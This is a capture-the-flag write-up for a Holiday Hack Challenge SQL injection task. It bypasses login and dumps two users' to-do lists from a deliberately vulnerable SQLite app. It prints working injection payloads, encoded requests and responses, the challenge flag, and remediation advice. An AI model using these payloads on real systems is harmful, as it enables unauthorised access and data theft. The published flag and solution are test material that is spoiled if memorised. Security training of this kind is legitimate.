+++
title = 'SQL Injection'
date = 2026-11-27T11:03:50+01:00
draft = false
weight = 8
description = 'Exploiting SQL injection in the North Pole Task Tracker to bypass authentication and recover both to-do lists.'
summary = 'From authentication bypass to SQLite schema enumeration and cross-user data exposure.'
tags = ['HHC2026']
categories = ['Challenge']
showTableOfContents = true
showReadingTime = true
+++

{{< katex >}}

![Sparkle Redberry](/characters/sql-injection-sparkleredberry.png)

## Objective

| Difficulty | Description |
| ---------- | ----------- |
| 1/5 | Sparkle Redberry in the Antechamber is helping Angel and Tinsel, who are locked out of the North Pole Task Tracker. Help them get back in and recover both to-do lists. |

## NPC mission statement

> Hey hey! Sparkle Redberry! Angel runs this whole expedition off checklists, so she and Tinsel have been testing a new to-do app for the workshop: the North Pole Task Tracker.
> 
> They each made an account and added some test tasks. Then, in a spectacular display of holiday organization, they both forgot their passwords. And guess who they asked to fix it? Me. Eek.
> 
> So it's all above board: they want their lists back, and I'm in over my head. I've got a list of elf names that might help you work out who has an account.
> 
> Could you find an account, get back into the app, and collect all the to-dos, both lists? Pretty please with holly on top? I'll keep puzzling out this glyph while you work. Deal? Deal!

## Solution

### Initial observations

The application for this challenge is the [North Pole Task Tracker](https://sqli.2026.holidayhackchallenge.com/). The objective is to recover the to-do lists belonging to Angel and Tinsel. Recovering their actual passwords is not necessarily a prerequisite for doing so.

Sparkle Redberry also provides a list of elf names:

```
jewel
noel
tinsel
sparkle
ribbbon
jingle
garland
piney
tangle
chimney
morcel
angel
poinsettia
wunorse
santa
pepper
james
```

### Investigation

#### Bypassing authentication

I started by looking at the login functionality. 

![Login page](/images/sql-injection-1.png)

Given the name of the challenge, SQL injection seemed like a reasonable place to start. Rather than guessing the password, I tested whether input could influence the authentication query. The first probe was a single `'` in the password field, to see whether it produced a database error:

![Login page showing the SQL injection error](/images/sql-injection-2.png)

The error indicated that input reached a SQL query. The following payload in the password field allowed me to log in:

```sql
') OR 1=1 --
```

The single quote and closing parenthesis are intended to terminate the existing expression. The `OR 1=1` introduces a condition that always evaluates to true, whereas `--` comments out the remainder of the SQL statement.

I did not have access to the server-side source code, so the exact authentication query is unknown. What I did establish, however, was that I could authenticate without knowing the password.

![Logged in](/images/sql-injection-3.png)

#### Investigating the search functionality

Getting into the application was only half the job. I still needed to retrieve the to-do list belonging to the other user.

The search functionality uses the `/api/todo` endpoint, passing the search term as a query parameter. I tested that input with a single quote (`'`) and inspected the response in the browser's Network panel. The error supported the hypothesis that the search parameter reached a SQL query:

![Search field was also vulnerable to SQL Injection attack](/images/sql-injection-4.png)

I used the following payload to test whether the result set contained at least four columns:

```sql
' ORDER BY 4--
```

The corresponding request was:

```http
GET /api/todo?search=%27%20ORDER%20BY%204--
```

The application returned the following JSON:

```json
[
  {
    "id": 1,
    "item": "Fetch Christmas Tree (the good one, not the Charlie Brown one)",
    "item_order": 1,
    "user_id": 1
  },
  {
    "id": 2,
    "item": "Untangle Christmas Lights (again)",
    "item_order": 2,
    "user_id": 1
  },
  {
    "id": 3,
    "item": "Stop re-gifting the fruitcake",
    "item_order": 3,
    "user_id": 1
  }
]
```

The response contained four named properties: `id`, `item`, `item_order` and `user_id`. More importantly, all three records belonged to the same user (`user_id = 1`). The `ORDER BY` test established that the query accepted a fourth column, but did not by itself establish the exact number of columns. I could test that next using a `UNION SELECT`.

#### Enumerating the database schema

I wanted to know a bit more about the database before proceeding. SQLite exposes information about its database objects through `sqlite_master`, which makes it useful for enumerating tables and their definitions.

I submitted the following payload:

```sql
' UNION SELECT NULL,name,sql,NULL FROM sqlite_master WHERE type='table'--
```

The corresponding request was:

```http
GET /api/todo?search=%27%20UNION%20SELECT%20NULL,name,sql,NULL%20FROM%20sqlite_master%20WHERE%20type=%27table%27--
```

The request succeeded. In addition to the three original to-do items, the response contained the definitions of five tables:

| Table | Purpose inferred from its schema |
| --- | --- |
| `hhc_completion` | Challenge completion tracking |
| `sessions` | Application session management |
| `sqlite_sequence` | SQLite autoincrement bookkeeping |
| `todo` | To-do items and their associated user IDs |
| `users` | User accounts and password fields |

The following two table definitions were particularly interesting (formatted for readability):

```sql
CREATE TABLE todo (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    user_id INTEGER NOT NULL,
    item TEXT NOT NULL,
    item_order INTEGER NOT NULL
);

CREATE TABLE users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT NOT NULL,
    password TEXT NOT NULL
);
```

This confirmed that the application was using SQLite and that the four-column `UNION SELECT` was compatible with the original query. It also established that the to-do items were stored in a single table, with `user_id` used to associate each item with its owner.

Now, this is interesting. If both users' to-do items reside in the same table, there is no need to retrieve their passwords or authenticate as both users. What I really need to do is get the application to return records regardless of their associated user ID.

#### Retrieving both to-do lists

With that in mind, I went back to the search parameter and supplied a considerably simpler payload:

```sql
' OR 1--
```

The corresponding request was:

```http
GET /api/todo?search=%27%20OR%201--
```

In SQLite, the integer `1` evaluates to true in a Boolean context. By introducing an unconditional `OR` expression, I was able to make the query return records outside the scope of the authenticated user.

The application returned the following:

```json
[
  {
    "id": 1,
    "item": "Fetch Christmas Tree (the good one, not the Charlie Brown one)",
    "item_order": 1,
    "user_id": 1
  },
  {
    "id": 2,
    "item": "Untangle Christmas Lights (again)",
    "item_order": 2,
    "user_id": 1
  },
  {
    "id": 3,
    "item": "Stop re-gifting the fruitcake",
    "item_order": 3,
    "user_id": 1
  },
  {
    "id": 4,
    "item": "Water the frost ferns before they judge me",
    "item_order": 1,
    "user_id": 2
  },
  {
    "id": 5,
    "item": "Reroute cryo-ice shipment to Sub-level 3",
    "item_order": 2,
    "user_id": 2
  },
  {
    "id": 6,
    "item": "Return the toolkit I borrowed from Ginger",
    "item_order": 3,
    "user_id": 2
  },
  {
    "id": 7,
    "item": "Tidy the inspection logs before audit",
    "item_order": 4,
    "user_id": 2
  },
  {
    "id": 8,
    "item": "Pick up new stockings, mine caught fire, long story",
    "item_order": 5,
    "user_id": 2
  },
  {
    "id": 9,
    "item": "URGENT before Christmas Eve -- confirm delivery. HHC{y0u_f0und_s0m30n3_3ls3s_t0d0_l1st}",
    "item_order": 6,
    "user_id": 2
  }
]
```

There we go. Instead of the three records belonging to user 1, the application now returned nine records belonging to two different users. The last item belonging to user 2 also contained the flag.

### Final result

The two SQL injection vulnerabilities allowed me to bypass authentication and subsequently retrieve both to-do lists from the database. The recovered records can be grouped as follows, with the owners corroborated by Sparkle Redberry's closing dialogue:

| User ID | Owner | Number of items |
| --- | --- | --- |
| 1 | Angel | 3 |
| 2 | Tinsel | 6 |

The flag was embedded in Tinsel's final to-do item (record ID 9):

```text
HHC{y0u_f0und_s0m30n3_3ls3s_t0d0_l1st}
```

From a security perspective, the interesting part of this challenge is that authentication was not the only boundary that failed. The search functionality also allowed an authenticated user to retrieve another user's data. Parameterised queries would address the SQL injection vulnerabilities, while server-side ownership checks must ensure that every returned to-do item belongs to the authenticated user.

Sparkle Redberry confirmed that both lists had been recovered. As it turns out, someone had been adding tasks to Tinsel's list, including rerouting a cryo-ice shipment, tidying inspection logs and confirming an urgent delivery before Christmas Eve. Apparently, recovering the lists was only the beginning of the story.

Upon logging out from the todo portal a confirmation message was shown I have completed the objective:

![Confirmation](/images/sql-injection-5.png)

## Customer assessment

**Finding and impact.** Unsafely constructed SQL enabled both authentication bypass and retrieval of another user's tasks. The recovered records establish cross-user exposure; the issue cannot be resolved by fixing only the login query.

**Recommendation.** Use parameterised queries in every database operation, including search, and enforce ownership in the server-side data access layer. Test with hostile input in both the password and search fields, then verify that an authenticated Angel session cannot retrieve Tinsel's records. The challenge demonstrates two boundaries: query syntax control and object-level authorisation.

## NPC closing words

> Woo-hoo, you did it! Both lists, safe and sound! Angel's is all tree-fetching and fruitcake. But look at Tinsel's: a cryo-ice shipment rerouted to Sub-level 3, inspection logs "tidied," and one delivery marked urgent before Christmas Eve.
> 
> Those weren't her test tasks when they started. Somebody's been adding to her list. Three cheers for evidence, I guess?
> 
> Three cheers! I finally worked out what this glyph says. It reads: "When the watch opens, its controller sees the world's hidden secrets." I've recorded that translation in your Story tab. Collect all seven, then take your notes to the altar in the Queen's Chamber.
> 
> I saved a copy of those to-dos. Tinsel? Tidy? She once lost a sleigh in her own garage. Something's off. She's right next door, in the big hall. Maybe go ask her.

## Hints

These hints were recorded in the game badge. Each title opens its original record.

**[The Password Field Believes You](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintSqlInjection1)** · *From Sparkle Redberry*

> The username field checks itself carefully. The password field is far more trusting. See what happens when you make the database say yes no matter what you typed.

**[Balance the Quotes](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintSqlInjection4)** · *From Sparkle Redberry*

> Sometimes you can't easily use -- in SQL injection without balancing other parts of the query. Balancing the quotes without using -- may be your easiest option.

**[Is Anybody Home?](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintSqlInjection3)** · *From Sparkle Redberry*

> The sign-up form tells you if a username is already taken. Maybe there's a way to use that with the list of elf names?

**[The Search Box Remembers Everyone](https://2026.holidayhackchallenge.com/badge?section=hint&id=hintSqlInjection2)** · *From Sparkle Redberry*

> A search filter built from raw input can be bent to look past its intended boundary. Think about what else lives in that same table.

